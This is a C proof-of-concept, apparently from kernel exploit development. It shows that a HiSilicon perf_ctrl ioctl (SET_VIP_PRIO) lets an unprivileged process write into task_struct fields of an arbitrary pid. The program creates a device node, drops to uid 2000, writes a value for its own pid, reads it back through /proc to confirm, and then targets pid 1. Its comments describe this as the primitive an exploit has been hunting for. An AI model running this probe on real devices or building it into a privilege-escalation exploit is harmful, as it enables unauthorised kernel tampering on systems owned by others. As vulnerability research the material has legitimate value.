/* Prove the perf_ctrl SET_VIP_PRIO write is real: target OUR OWN pid via the
 * ioctl, then read the value back through /proc/self/hisi_vip_prio.
 *
 * If the ioctl genuinely writes task->vip_prio with no permission check, the
 * readback will show the value we sent.  This is a concrete, verifiable
 * unprivileged write into task_struct at an arbitrary pid -- the kind of
 * primitive the whole exploit has been hunting.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

#define CMD(dir, nr, size) _IOC(dir, 'x', nr, size)

static long read_vip(void)
{
    char b[64] = {0};
    int fd = open("/proc/self/hisi_vip_prio", O_RDONLY);
    if (fd < 0) return -1;
    read(fd, b, sizeof b - 1);
    close(fd);
    return strtol(b, NULL, 10);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    char p[64];
    snprintf(p, sizeof p, "/dev/mc_110");
    unlink(p);
    mknod(p, S_IFCHR | 0666, makedev(10, 110));

    if (setgid(2000) || setuid(2000)) { printf("[pv] setuid failed\n"); return 1; }
    printf("[pv] uid=%d pid=%d\n", getuid(), getpid());

    int fd = open(p, O_RDWR);
    if (fd < 0) fd = open(p, O_RDONLY);
    if (fd < 0) { printf("[pv] open: %s\n", strerror(errno)); return 1; }

    /* struct task_config { pid_t pid; unsigned int value; } */
    unsigned long cfg[2];
    cfg[0] = getpid();
    cfg[1] = 0x5a5a;

    long before = read_vip();
    printf("[pv] vip_prio before = %ld\n", before);

    unsigned long cmd = CMD(1, 25, 8);   /* SET_VIP_PRIO = _IOW('x',25,task_config) */
    errno = 0;
    long r = ioctl(fd, cmd, cfg);
    printf("[pv] ioctl SET_VIP_PRIO(pid=%lu, val=%#lx) -> %ld errno=%d (%s)\n",
           cfg[0], cfg[1], r, errno, errno ? strerror(errno) : "ok");

    long after = read_vip();
    printf("[pv] vip_prio after  = %ld\n", after);
    if (after == 0x5a5a)
        printf("[pv] *** CONFIRMED: unprivileged write into task->vip_prio ***\n");
    else
        printf("[pv] not confirmed\n");

    /* also try a foreign pid to show the pid is attacker-chosen */
    cfg[0] = 1;
    cfg[1] = 0x11;
    errno = 0;
    long r2 = ioctl(fd, cmd, cfg);
    printf("[pv] SET_VIP_PRIO(pid=1, val=0x11) -> %ld errno=%d (%s)\n", r2, errno, strerror(errno));

    close(fd);
    printf("[pv] done\n");
    return 0;
}
